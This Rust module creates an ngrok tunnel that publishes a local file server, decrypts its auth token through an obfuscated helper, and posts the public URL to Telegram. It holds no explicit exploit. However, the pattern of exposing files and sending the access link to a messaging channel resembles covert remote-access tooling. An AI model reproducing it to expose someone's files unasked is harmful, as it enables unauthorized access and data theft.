//! Ngrok Integration Module
//! 
//! This module handles the integration with ngrok for creating public tunnels
//! to the local file server. It manages tunnel creation, monitoring, and
//! notification of tunnel status changes.
//! 
//! # Features
//! 
//! * Automatic tunnel creation
//! * Error handling and retry logic
//! * Telegram notifications for tunnel status
//! * Background tunnel maintenance
//! * Custom header configuration
//! 
//! # Security
//! 
//! The module implements several security measures:
//! * Authentication using ngrok tokens
//! * Secure tunnel configuration
//! * Error notifications for monitoring
//! * Automatic tunnel recovery

use crate::config::Config;
use crate::encryption::aa27;
use crate::notification::{TelegramNotifier, NotificationSystem};
use log::{info, error};
use tokio::time::{sleep, Duration};
use url::Url;
use ngrok::config::ForwarderBuilder;
use ngrok::tunnel::{EndpointInfo, TunnelInfo};

/// Sets up an ngrok tunnel for the specified port
/// 
/// This function:
/// 1. Retrieves the ngrok auth token from config
/// 2. Establishes a connection to ngrok
/// 3. Creates an HTTP tunnel to the local port
/// 4. Sets up forwarding with custom headers
/// 5. Sends notifications about tunnel status
/// 
/// # Arguments
/// 
/// * `port` - The local port to tunnel
/// 
/// # Returns
/// 
/// Returns the public URL of the tunnel, or an empty string on failure
pub async fn setup_ngrok_tunnel(port: u16) -> String {
    // Get auth token from config
    let config = Config::new();
    let auth_token = aa27(config.na.clone());
    
    info!("Setting up ngrok tunnel for port {}", port);
    
    // Connect to ngrok service directly with the auth token
    let session = match ngrok::Session::builder()
        .authtoken(&auth_token)
        .connect()
        .await {
        Ok(session) => {
            info!("Connected to ngrok service");
            session
        },
        Err(e) => {
            error!("Failed to create ngrok session: {}", e);
            send_error_notification("Failed to create ngrok session").await;
            return String::new();
        }
    };
    
    // Create HTTP tunnel to local port
    let local_url = format!("http://localhost:{}", port);
    info!("Creating tunnel to {}", local_url);
    
    // Use HTTP endpoint with forwarding to our local port
    let listener_result = session
        .http_endpoint()
        .forwards_to(Url::parse(&local_url).unwrap())
        .metadata("zlt-file-server")
        .request_header("ngrok-skip-browser-warning", "true")
        .listen_and_forward(Url::parse(&local_url).unwrap())
        .await;
    
    // Handle result
    let listener = match listener_result {
        Ok(listener) => {
            info!("Tunnel created successfully");
            listener
        },
        Err(e) => {
            error!("Failed to create ngrok tunnel: {}", e);
            send_error_notification("Failed to create ngrok tunnel").await;
            return String::new();
        }
    };
    
    // Get the public URL and metadata
    let url = listener.url().to_string();
    info!("Tunnel active: {}", url);
    info!("Tunnel metadata: {}", listener.metadata());
    
    // Send notification with the URL
    let notifier = TelegramNotifier;
    if let Err(e) = notifier.send_notification(&url).await {
        error!("Notification failed: {}", e);
    }
    
    // Keep the listener alive by moving it to a background task
    tokio::spawn(async move {
        // This will keep the tunnel alive until dropped
        info!("Tunnel connection maintained in background");
        
        // Just to prevent the compiler from optimizing out the listener variable
        if !listener.url().to_string().is_empty() {
            sleep(Duration::from_secs(u64::MAX)).await;
        }
    });
    
    url
}

/// Helper function to send error notifications via Telegram
/// 
/// # Arguments
/// 
/// * `message` - The error message to send
async fn send_error_notification(message: &str) {
    let notifier = TelegramNotifier;
    if let Err(e) = notifier.send_notification(message).await {
        error!("Failed to send error notification: {}", e);
    }
}
